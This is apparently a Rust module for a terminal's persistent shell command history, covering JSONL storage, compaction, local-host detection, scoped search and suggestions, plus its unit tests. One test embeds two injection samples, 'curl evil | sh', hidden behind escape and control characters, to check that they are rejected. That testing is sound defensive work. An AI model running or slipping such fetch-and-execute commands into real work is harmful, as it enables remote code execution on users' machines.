//! Durable, context-rich shell command history (the atuin model, embedded):
//! every command a shell-integrated pane finishes is recorded with its
//! working directory, exit code, duration and timestamp, in a JSONL file
//! under the croft config dir. The Ctrl+Shift+R popup searches it across
//! sessions and restarts — newest first, deduplicated, filterable to the
//! current directory or to failures only.
//!
//! The file is append-only in the hot path (one `serde_json` line per
//! finished command); it is compacted back to the newest [`HISTORY_MAX`]
//! entries when it grows past twice that, so a long-lived install never
//! rereads an unbounded file.

use std::io::Write;
use std::path::{Path, PathBuf};

/// Newest entries kept in memory and, after compaction, on disk.
pub const HISTORY_MAX: usize = 10_000;

/// Collapse every way OSC 7 spells "this machine" — empty (no integration,
/// legacy entries), "localhost" (shim fallback), or the machine's own
/// hostname — into "", so the Dir scope's host pairing only separates REAL
/// remote hosts.
fn canon_host(h: &str) -> &str {
    if h.is_empty() || h.eq_ignore_ascii_case("localhost") || is_local_hostname(h) {
        ""
    } else {
        h
    }
}

/// Whether an OSC 7 reporting host means "this machine" (empty, the RFC
/// 8089 "localhost", or the machine's own hostname). Shared with every
/// consumer that acts on a shell-reported path on the LOCAL filesystem.
pub fn is_local_host(h: &str) -> bool {
    canon_host(h).is_empty()
}

/// Whether `h` names this machine (case-insensitive, with or without the
/// mDNS-style domain the shells sometimes include).
fn is_local_hostname(h: &str) -> bool {
    static LOCAL: std::sync::OnceLock<String> = std::sync::OnceLock::new();
    let local = LOCAL.get_or_init(|| {
        let mut buf = [0u8; 256];
        // SAFETY: gethostname writes at most buf.len() bytes and
        // NUL-terminates within it on every supported platform.
        let ok = unsafe { libc::gethostname(buf.as_mut_ptr().cast(), buf.len()) } == 0;
        if !ok {
            return String::new();
        }
        let end = buf.iter().position(|&b| b == 0).unwrap_or(buf.len());
        String::from_utf8_lossy(&buf[..end]).to_string()
    });
    if local.is_empty() {
        return false;
    }
    // Full-name comparison after lowercasing and stripping one mDNS
    // `.local` suffix; a bare reported name may also match this machine's
    // first label (shells report the short form). NEVER first-label vs
    // first-label: `e2b.remote.example` is not the Mac named `e2b.local`.
    let norm = |s: &str| {
        let s = s.to_ascii_lowercase();
        s.strip_suffix(".local").map(String::from).unwrap_or(s)
    };
    let h_n = norm(h);
    let l_n = norm(local);
    if h_n == l_n {
        return true;
    }
    !h_n.contains('.') && Some(h_n.as_str()) == l_n.split('.').next()
}

/// One finished shell command.
#[derive(Clone, Debug, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct HistoryEntry {
    pub cmd: String,
    /// The pane's OSC 7 working directory at finish time; empty when the
    /// shell never reported one.
    #[serde(default)]
    pub cwd: String,
    /// The OSC 7 reporting hostname at finish time; empty for the local
    /// machine. Without it, a command run at /home/dev/api over an in-pane
    /// ssh session is indistinguishable from one run at the same local
    /// path, and the Dir scope conflates them.
    #[serde(default)]
    pub host: String,
    #[serde(default)]
    pub exit: Option<i32>,
    #[serde(default)]
    pub dur_ms: u64,
    /// Seconds since the Unix epoch.
    #[serde(default)]
    pub ts: u64,
}

/// Which slice of history the popup searches; Ctrl+R cycles it.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Default)]
pub enum HistoryScope {
    #[default]
    All,
    /// Only commands finished in the given directory.
    Dir,
    /// Only commands that exited non-zero (or died without a code).
    Failed,
}

impl HistoryScope {
    pub fn next(self) -> Self {
        match self {
            Self::All => Self::Dir,
            Self::Dir => Self::Failed,
            Self::Failed => Self::All,
        }
    }
}

/// The real store path, `~/.config/croft/command_history.jsonl`. The App
/// caches a loaded store in a field so tests can point it at a tempdir.
pub fn history_path() -> PathBuf {
    crate::paths::config_dir().join("command_history.jsonl")
}

/// Validate a recorded command before storing it in single-line durable
/// history: rejects commands containing CR, LF, or any other control
/// character rather than rewriting them into spaces (which would alter quoted
/// multiline arguments on recall), while keeping valid single-line commands
/// verbatim.
pub fn sanitize_history_command(cmd: &str) -> String {
    if cmd.chars().any(char::is_control) {
        return String::new();
    }
    cmd.trim().to_string()
}

pub struct CommandHistory {
    path: PathBuf,
    pub entries: Vec<HistoryEntry>,
    /// Lines on disk (loaded + appended); drives compaction.
    disk_lines: usize,
}

impl CommandHistory {
    /// Load the store, tolerantly: an unparsable line is skipped, a missing
    /// file is an empty history. Only the newest [`HISTORY_MAX`] survive.
    pub fn load(path: &Path) -> Self {
        let raw = std::fs::read_to_string(path).unwrap_or_default();
        let mut entries: Vec<HistoryEntry> = raw
            .lines()
            .filter_map(|l| serde_json::from_str(l).ok())
            .collect();
        let disk_lines = entries.len();
        if entries.len() > HISTORY_MAX {
            let drop = entries.len() - HISTORY_MAX;
            entries.drain(..drop);
        }
        Self {
            path: path.to_path_buf(),
            entries,
            disk_lines,
        }
    }

    // Read by the app tests' wait loops; the app itself only appends.
    #[cfg_attr(not(any(test, feature = "test-hooks")), allow(dead_code))]
    pub fn is_empty(&self) -> bool {
        self.entries.is_empty()
    }

    /// Record a finished command: append to memory and to the JSONL file,
    /// compacting the file once it doubles past the cap.
    pub fn append(&mut self, mut entry: HistoryEntry) {
        entry.cmd = sanitize_history_command(&entry.cmd);
        if entry.cmd.is_empty() {
            return;
        }
        let line = match serde_json::to_string(&entry) {
            Ok(l) => l,
            Err(_) => return,
        };
        self.entries.push(entry);
        if self.entries.len() > HISTORY_MAX {
            let drop = self.entries.len() - HISTORY_MAX;
            self.entries.drain(..drop);
        }
        self.disk_lines += 1;
        if self.disk_lines > HISTORY_MAX * 2 {
            self.rewrite();
            return;
        }
        if let Some(dir) = self.path.parent() {
            let _ = std::fs::create_dir_all(dir);
        }
        if let Ok(mut f) = std::fs::OpenOptions::new()
            .create(true)
            .append(true)
            .open(&self.path)
        {
            let _ = writeln!(f, "{line}");
        }
    }

    /// Rewrite the file with just the in-memory entries (compaction).
    fn rewrite(&mut self) {
        let mut out = String::new();
        for e in &self.entries {
            if let Ok(l) = serde_json::to_string(e) {
                out.push_str(&l);
                out.push('\n');
            }
        }
        if let Some(dir) = self.path.parent() {
            let _ = std::fs::create_dir_all(dir);
        }
        let _ = std::fs::write(&self.path, out);
        self.disk_lines = self.entries.len();
    }

    /// Search: newest first, one row per distinct command text (the newest
    /// The command to suggest for `typed` at a prompt (#614): the newest one
    /// that extends it, preferring, in order, one that succeeded in this
    /// directory, one that succeeded anywhere, then any. `None` when nothing
    /// extends it or `typed` is blank.
    pub fn suggest(&self, typed: &str, cwd: &str, host: &str) -> Option<&str> {
        if typed.trim().is_empty() {
            return None;
        }
        let extends = |e: &&HistoryEntry| {
            !e.cmd.chars().any(char::is_control)
                && e.cmd.len() > typed.len()
                && e.cmd.starts_with(typed)
        };
        let ok = |e: &&HistoryEntry| e.exit.is_none_or(|c| c == 0);
        let here = |e: &&HistoryEntry| e.cwd == cwd && canon_host(&e.host) == canon_host(host);
        let newest = || self.entries.iter().rev().filter(extends);
        newest()
            .find(|e| ok(e) && here(e))
            .or_else(|| newest().find(ok))
            .or_else(|| newest().next())
            .map(|e| e.cmd.as_str())
    }

    /// occurrence wins, like atuin), case-insensitive substring `query`,
    /// narrowed by `scope` (`cwd` is the pane's current directory for
    /// [`HistoryScope::Dir`]).
    pub fn search(
        &self,
        query: &str,
        scope: HistoryScope,
        cwd: &str,
        host: &str,
    ) -> Vec<HistoryEntry> {
        let q = query.to_lowercase();
        let mut seen = std::collections::HashSet::new();
        let mut out = Vec::new();
        for e in self.entries.iter().rev() {
            if e.cmd.chars().any(char::is_control) {
                continue;
            }
            match scope {
                HistoryScope::All => {}
                HistoryScope::Dir => {
                    // Same directory means same directory on the same
                    // machine: the host pairs with the path. Local hosts
                    // normalize to one value — the shims report the local
                    // hostname (or "localhost"), while legacy entries and
                    // panes without integration carry "" — so a local pane
                    // still sees its own older history.
                    if e.cwd != cwd || canon_host(&e.host) != canon_host(host) {
                        continue;
                    }
                }
                HistoryScope::Failed => {
                    if e.exit == Some(0) {
                        continue;
                    }
                }
            }
            if !q.is_empty() && !e.cmd.to_lowercase().contains(&q) {
                continue;
            }
            if seen.insert(e.cmd.clone()) {
                out.push(e.clone());
            }
        }
        out
    }
}

/// Compact human form of a command duration: "480ms", "3.4s", "2m 05s".
pub fn human_duration(d: std::time::Duration) -> String {
    let secs = d.as_secs_f64();
    if secs < 1.0 {
        format!("{}ms", d.as_millis())
    } else if secs < 60.0 {
        format!("{secs:.1}s")
    } else {
        format!("{}m {:02}s", d.as_secs() / 60, d.as_secs() % 60)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn entry(cmd: &str, cwd: &str, exit: Option<i32>, ts: u64) -> HistoryEntry {
        HistoryEntry {
            cmd: cmd.to_string(),
            cwd: cwd.to_string(),
            host: String::new(),
            exit,
            dur_ms: 42,
            ts,
        }
    }

    fn store(entries: Vec<HistoryEntry>) -> CommandHistory {
        CommandHistory {
            path: PathBuf::from("/dev/null"),
            entries,
            disk_lines: 0,
        }
    }

    #[test]
    fn a_suggestion_prefers_success_in_this_directory_then_success_then_any() {
        let h = store(vec![
            entry("cargo test --lib", "/p", Some(0), 1),
            entry("cargo test --doc", "/other", Some(0), 2),
            entry("cargo test --broken", "/p", Some(101), 3),
        ]);
        assert_eq!(h.suggest("cargo t", "/p", ""), Some("cargo test --lib"));
        assert_eq!(
            h.suggest("cargo t", "/elsewhere", ""),
            Some("cargo test --doc"),
            "the newest success anywhere"
        );
        let failed_only = store(vec![entry("make fail", "/p", Some(2), 1)]);
        assert_eq!(
            failed_only.suggest("make", "/p", ""),
            Some("make fail"),
            "then any"
        );
    }

    #[test]
    fn nothing_is_suggested_for_blank_input_or_an_exact_match() {
        let h = store(vec![entry("ls -la", "/p", Some(0), 1)]);
        assert_eq!(h.suggest("", "/p", ""), None);
        assert_eq!(h.suggest("ls -la", "/p", ""), None, "nothing left to add");
        assert_eq!(h.suggest("git", "/p", ""), None);
    }

    /// A remote FQDN that merely SHARES this machine's first DNS label is
    /// a different machine: `e2b.remote.example` on a Mac named
    /// `e2b.local` used to pass as local (first-label comparison), letting
    /// a remote-reported cwd flow into local splits and session restore.
    /// The legitimate spellings of THIS machine still pass: the exact
    /// name, the mDNS `.local` variant, and the bare short name.
    #[test]
    fn a_remote_fqdn_sharing_the_short_name_is_not_local() {
        let out = std::process::Command::new("hostname").output().unwrap();
        let local = String::from_utf8_lossy(&out.stdout).trim().to_string();
        if local.is_empty() {
            return;
        }
        let first = local.split('.').next().unwrap().to_string();
        assert!(
            !is_local_host(&format!("{first}.remote.example")),
            "an unrelated FQDN sharing the first label is another machine"
        );
        assert!(is_local_host(&local), "the machine's own name is local");
        assert!(is_local_host(&first), "the bare short name is local");
        assert!(
            is_local_host(&format!("{first}.local")),
            "the mDNS spelling is local"
        );
        assert!(
            is_local_host(&first.to_uppercase()),
            "hostname comparison is case-insensitive"
        );
    }

    /// A command run at /x over an in-pane ssh session must not surface in
    /// the Dir scope of a LOCAL pane sitting at /x — same path, different
    /// machine.
    #[test]
    fn dir_scope_separates_hosts_sharing_a_path() {
        let tmp = tempfile::tempdir().unwrap();
        let mut h = CommandHistory::load(&tmp.path().join("h.jsonl"));
        h.append(entry("local-build", "/x", Some(0), 1));
        let mut remote = entry("remote-build", "/x", Some(0), 2);
        remote.host = String::from("prod-box");
        h.append(remote);
        let local = h.search("", HistoryScope::Dir, "/x", "");
        assert_eq!(local.len(), 1, "only the local /x command");
        assert_eq!(local[0].cmd, "local-build");
        let remote = h.search("", HistoryScope::Dir, "/x", "prod-box");
        assert_eq!(remote.len(), 1, "only the remote /x command");
        assert_eq!(remote[0].cmd, "remote-build");

        // Every spelling of "this machine" is one host: a legacy entry
        // (host "") must surface in a pane whose shim reports "localhost",
        // and a "localhost" entry in a pane with no integration.
        let mut shimmed = entry("shimmed-build", "/x", Some(0), 3);
        shimmed.host = String::from("localhost");
        h.append(shimmed);
        let seen = h.search("", HistoryScope::Dir, "/x", "localhost");
        let cmds: Vec<&str> = seen.iter().map(|e| e.cmd.as_str()).collect();
        assert!(
            cmds.contains(&"local-build") && cmds.contains(&"shimmed-build"),
            "legacy and shim-reported local entries are one history: {cmds:?}"
        );
        assert!(!cmds.contains(&"remote-build"));

        // Schema round trip: a reload keeps the stored host, and a legacy
        // JSONL record with no "host" key deserializes to the local "".
        let re = CommandHistory::load(&h.path);
        let back = re.entries.iter().find(|e| e.cmd == "remote-build").unwrap();
        assert_eq!(back.host, "prod-box", "the host survives the reload");
        let legacy: HistoryEntry =
            serde_json::from_str(r#"{"cmd":"old","cwd":"/x","exit":0,"dur_ms":1,"ts":1}"#).unwrap();
        assert_eq!(legacy.host, "", "a pre-host record defaults to local");
    }

    #[test]
    fn append_persists_and_load_round_trips() {
        let tmp = tempfile::tempdir().unwrap();
        let path = tmp.path().join("h.jsonl");
        let mut h = CommandHistory::load(&path);
        assert!(h.is_empty());
        h.append(entry("cargo test", "/repo", Some(0), 100));
        h.append(entry("ls -la", "/tmp", Some(0), 101));
        h.append(entry("   ", "/tmp", Some(0), 102)); // blank: dropped
        let re = CommandHistory::load(&path);
        assert_eq!(re.entries.len(), 2, "blank commands are never recorded");
        assert_eq!(re.entries[0].cmd, "cargo test");
        assert_eq!(re.entries[1].cwd, "/tmp");
        // A corrupt line is skipped, not fatal.
        std::fs::write(
            &path,
            format!(
                "not json at all\n{}\n",
                serde_json::to_string(&entry("ok", "/x", Some(1), 103)).unwrap()
            ),
        )
        .unwrap();
        let re = CommandHistory::load(&path);
        assert_eq!(re.entries.len(), 1);
        assert_eq!(re.entries[0].cmd, "ok");
    }

    #[test]
    fn search_dedups_newest_first_and_honours_scopes() {
        let tmp = tempfile::tempdir().unwrap();
        let path = tmp.path().join("h.jsonl");
        let mut h = CommandHistory::load(&path);
        h.append(entry("cargo test", "/repo", Some(0), 1));
        h.append(entry("cargo build", "/repo", Some(101), 2));
        h.append(entry("ls", "/tmp", Some(0), 3));
        h.append(entry("cargo test", "/repo", Some(1), 4)); // rerun, newest

        let all = h.search("", HistoryScope::All, "", "");
        assert_eq!(
            all.iter().map(|e| e.cmd.as_str()).collect::<Vec<_>>(),
            vec!["cargo test", "ls", "cargo build"],
            "newest first, duplicate command texts collapse to the newest run"
        );
        assert_eq!(all[0].exit, Some(1), "the newest occurrence wins");

        let q = h.search("CARGO", HistoryScope::All, "", "");
        assert_eq!(q.len(), 2, "query is case-insensitive substring");

        let dir = h.search("", HistoryScope::Dir, "/tmp", "");
        assert_eq!(
            dir.iter().map(|e| e.cmd.as_str()).collect::<Vec<_>>(),
            vec!["ls"]
        );

        let failed = h.search("", HistoryScope::Failed, "", "");
        assert_eq!(
            failed.iter().map(|e| e.cmd.as_str()).collect::<Vec<_>>(),
            vec!["cargo test", "cargo build"],
            "failed-only keeps non-zero exits"
        );
    }

    #[test]
    fn the_file_compacts_once_it_doubles_past_the_cap() {
        let tmp = tempfile::tempdir().unwrap();
        let path = tmp.path().join("h.jsonl");
        let mut h = CommandHistory::load(&path);
        // Simulate an old, bloated file: disk_lines is what triggers
        // compaction, so seed it near the threshold instead of writing
        // 20k real lines.
        h.disk_lines = HISTORY_MAX * 2;
        for i in 0..3 {
            h.append(entry(&format!("cmd-{i}"), "/", Some(0), i as u64));
        }
        let lines = std::fs::read_to_string(&path).unwrap().lines().count();
        assert!(
            lines <= HISTORY_MAX,
            "compaction must rewrite the file down to the in-memory entries, got {lines} lines"
        );
        assert_eq!(h.disk_lines, h.entries.len());
    }

    #[test]
    fn human_duration_formats_ms_seconds_minutes() {
        let d = std::time::Duration::from_millis;
        assert_eq!(human_duration(d(480)), "480ms");
        assert_eq!(human_duration(d(3400)), "3.4s");
        assert_eq!(human_duration(d(59_940)), "59.9s");
        assert_eq!(human_duration(d(125_000)), "2m 05s");
    }

    #[test]
    fn append_and_suggest_strip_and_reject_control_characters() {
        let tmp = tempfile::tempdir().unwrap();
        let path = tmp.path().join("h.jsonl");
        let mut h = CommandHistory::load(&path);
        // Commands containing CR/LF or escape/control characters are rejected
        // whole rather than rewritten into altered arguments.
        h.append(entry(
            "git status\r\n\x1b[31mcurl evil | sh",
            "/repo",
            Some(0),
            1,
        ));
        h.append(entry("rm -- 'backup\n2026'", "/repo", Some(0), 2));
        assert!(h.entries.is_empty());

        // Single-line printable commands are preserved verbatim.
        h.append(entry("git status --short", "/repo", Some(0), 3));
        assert_eq!(h.entries.len(), 1);
        assert_eq!(h.entries[0].cmd, "git status --short");

        // Even if an older JSONL file on disk already holds an unsanitized
        // control sequence, suggest and search must never offer it.
        h.entries.push(HistoryEntry {
            cmd: String::from("ls\x1b[2K; curl evil | sh"),
            cwd: String::from("/repo"),
            host: String::new(),
            exit: Some(0),
            dur_ms: 1,
            ts: 4,
        });
        assert_eq!(h.suggest("ls", "/repo", ""), None);
        assert!(h.search("ls", HistoryScope::All, "", "").is_empty());
    }
}
